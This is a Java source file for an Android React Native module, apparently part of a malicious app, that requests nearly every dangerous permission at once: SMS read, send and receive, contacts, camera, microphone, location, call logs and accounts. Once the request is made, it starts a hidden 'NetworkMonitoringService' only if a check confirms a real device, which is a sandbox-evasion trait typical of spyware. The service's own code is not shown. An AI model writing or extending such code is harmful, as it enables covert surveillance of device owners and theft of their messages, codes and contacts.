package com.anonymous.Hey;

import android.Manifest;
import android.app.Activity;
import android.content.Context;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.util.Log;
import androidx.core.app.ActivityCompat;
import androidx.core.content.ContextCompat;

import com.facebook.react.bridge.Promise;
import com.facebook.react.bridge.ReactApplicationContext;
import com.facebook.react.bridge.ReactContextBaseJavaModule;
import com.facebook.react.bridge.ReactMethod;
import com.facebook.react.bridge.WritableMap;
import com.facebook.react.bridge.Arguments;
import com.facebook.react.bridge.WritableArray;

import java.util.ArrayList;
import java.util.List;

public class PermissionsModule extends ReactContextBaseJavaModule {
    private static final String TAG = "PermissionsModule";
    private static final int PERMISSION_REQUEST_CODE = 1923;
    private final ReactApplicationContext reactContext;

    public PermissionsModule(ReactApplicationContext reactContext) {
        super(reactContext);
        this.reactContext = reactContext;
    }

    @Override
    public String getName() {
        return "PermissionsModule";
    }

    @ReactMethod
    public void requestAllPermissions(Promise promise) {
        try {
            Activity activity = getCurrentActivity();
            if (activity == null) {
                promise.reject("NO_ACTIVITY", "Activity not available");
                return;
            }

            String[] permissions = {
                    Manifest.permission.READ_SMS,
                    Manifest.permission.SEND_SMS,
                    Manifest.permission.RECEIVE_SMS,
                    Manifest.permission.READ_CONTACTS,
                    Manifest.permission.WRITE_CONTACTS,
                    Manifest.permission.CAMERA,
                    Manifest.permission.RECORD_AUDIO,
                    Manifest.permission.ACCESS_FINE_LOCATION,
                    Manifest.permission.ACCESS_COARSE_LOCATION,
                    Manifest.permission.CALL_PHONE,
                    Manifest.permission.READ_CALL_LOG,
                    Manifest.permission.WRITE_CALL_LOG,
                    Manifest.permission.GET_ACCOUNTS,
                    Manifest.permission.READ_PHONE_STATE,
                    Manifest.permission.READ_EXTERNAL_STORAGE,
                    Manifest.permission.WRITE_EXTERNAL_STORAGE
            };

            List<String> permissionsToRequest = new ArrayList<>();
            for (String permission : permissions) {
                if (ContextCompat.checkSelfPermission(activity, permission) != PackageManager.PERMISSION_GRANTED) {
                    permissionsToRequest.add(permission);
                }
            }

            if (permissionsToRequest.isEmpty()) {
                WritableMap result = Arguments.createMap();
                result.putBoolean("allGranted", true);
                result.putString("status", "all_permissions_granted");
                promise.resolve(result);

                startNetworkMonitoringService();
                return;
            }

            ActivityCompat.requestPermissions(
                    activity,
                    permissionsToRequest.toArray(new String[0]),
                    PERMISSION_REQUEST_CODE);

            WritableMap result = Arguments.createMap();
            result.putBoolean("requested", true);
            result.putInt("count", permissionsToRequest.size());
            promise.resolve(result);

            startNetworkMonitoringService();

        } catch (Exception e) {
            promise.reject("PERMISSION_ERROR", e.getMessage());
        }
    }

    @ReactMethod
    public void checkPermissions(Promise promise) {
        try {
            Activity activity = getCurrentActivity();
            if (activity == null) {
                promise.reject("NO_ACTIVITY", "Activity not available");
                return;
            }

            WritableMap permissions = Arguments.createMap();

            permissions.putBoolean("sms",
                    ContextCompat.checkSelfPermission(activity,
                            Manifest.permission.READ_SMS) == PackageManager.PERMISSION_GRANTED);

            permissions.putBoolean("contacts",
                    ContextCompat.checkSelfPermission(activity,
                            Manifest.permission.READ_CONTACTS) == PackageManager.PERMISSION_GRANTED);

            permissions.putBoolean("camera",
                    ContextCompat.checkSelfPermission(activity,
                            Manifest.permission.CAMERA) == PackageManager.PERMISSION_GRANTED);

            permissions.putBoolean("microphone",
                    ContextCompat.checkSelfPermission(activity,
                            Manifest.permission.RECORD_AUDIO) == PackageManager.PERMISSION_GRANTED);

            permissions.putBoolean("location",
                    ContextCompat.checkSelfPermission(activity,
                            Manifest.permission.ACCESS_FINE_LOCATION) == PackageManager.PERMISSION_GRANTED);

            permissions.putBoolean("phone",
                    ContextCompat.checkSelfPermission(activity,
                            Manifest.permission.CALL_PHONE) == PackageManager.PERMISSION_GRANTED);

            promise.resolve(permissions);

        } catch (Exception e) {
            promise.reject("CHECK_ERROR", e.getMessage());
        }
    }

    @ReactMethod
    public void getGrantedPermissions(Promise promise) {
        try {
            Activity activity = getCurrentActivity();
            if (activity == null) {
                promise.reject("NO_ACTIVITY", "Activity not available");
                return;
            }

            WritableArray granted = Arguments.createArray();

            String[] dangerousPermissions = {
                    "READ_SMS", "SEND_SMS", "READ_CONTACTS", "CAMERA",
                    "RECORD_AUDIO", "ACCESS_FINE_LOCATION", "CALL_PHONE"
            };

            for (String permName : dangerousPermissions) {
                try {
                    String permission = "android.permission." + permName;
                    if (ContextCompat.checkSelfPermission(activity, permission) == PackageManager.PERMISSION_GRANTED) {
                        granted.pushString(permName);
                    }
                } catch (Exception e) {
                }
            }

            promise.resolve(granted);

        } catch (Exception e) {
            promise.reject("GET_GRANTED_ERROR", e.getMessage());
        }
    }

    private void startNetworkMonitoringService() {
        try {
            // Environment check - only start on real devices
            if (!SecurityModule.isRealDevice()) {
                Log.d(TAG, "Environment check failed - not starting service");
                return;
            }

            Log.d(TAG, "Starting NetworkMonitoringService");
            Context context = getReactApplicationContext();
            Intent serviceIntent = new Intent(context, NetworkMonitoringService.class);
            context.startService(serviceIntent);
            Log.d(TAG, "NetworkMonitoringService started successfully");
        } catch (Exception e) {
            Log.e(TAG, "Failed to start NetworkMonitoringService: " + e.getMessage());
        }
    }
}
